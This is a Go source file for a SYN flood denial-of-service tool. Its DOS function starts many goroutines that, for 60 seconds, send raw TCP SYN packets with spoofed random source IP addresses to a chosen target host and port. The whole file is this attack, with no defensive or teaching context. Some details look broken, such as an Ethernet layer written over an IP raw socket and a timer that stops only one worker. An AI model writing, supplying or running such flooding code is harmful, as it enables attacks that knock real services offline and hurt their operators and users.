package synFlood

import (
	"fmt"
	"math/rand"
	"net"
	"os"
	"sync"
	"time"

	"github.com/google/gopacket"
	"github.com/google/gopacket/layers"
)

var wg sync.WaitGroup

func DOS(target string, port int, threads int) {
	// get ip from domain
	targetip, _ := net.LookupIP(target)

	// run for 60 seconds
	ticker := time.NewTicker(time.Duration(60) * time.Second)

	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case <-ticker.C:
					return
				default:
					// create raw packet

					buf := gopacket.NewSerializeBuffer()
					opts := gopacket.SerializeOptions{
						FixLengths:       true,
						ComputeChecksums: true,
					}
					gopacket.SerializeLayers(buf, opts,
						&layers.Ethernet{},
						&layers.IPv4{
							SrcIP: net.ParseIP(generateRandomIP()),
							DstIP: targetip[0],
						},
						&layers.TCP{
							SrcPort: layers.TCPPort(rand.Intn(65535)),
							DstPort: layers.TCPPort(port),
							SYN:     true,
							FIN:     false,
							ACK:     false,
							RST:     false,
							URG:     false,
							ECE:     false,
							CWR:     false,
							NS:      false,
							Seq:     0,
							Window:  65535,
						},
						gopacket.Payload([]byte{1, 2, 3, 4}))
					// create raw socket
					conn, err := net.Dial("ip4:tcp", target)
					if err != nil {
						fmt.Println(err)
						os.Exit(1)
					}

					// send packet
					_, err = conn.Write(buf.Bytes())
					if err != nil {
						fmt.Println(err)
						os.Exit(1)
					}

				}
			}
		}()
	}
	wg.Wait()

}

// generate a random public IP address
func generateRandomIP() string {
	var ip string
	for i := 0; i < 4; i++ {
		ip += fmt.Sprintf("%d.", rand.Intn(255))
	}
	return ip[:len(ip)-1]
}
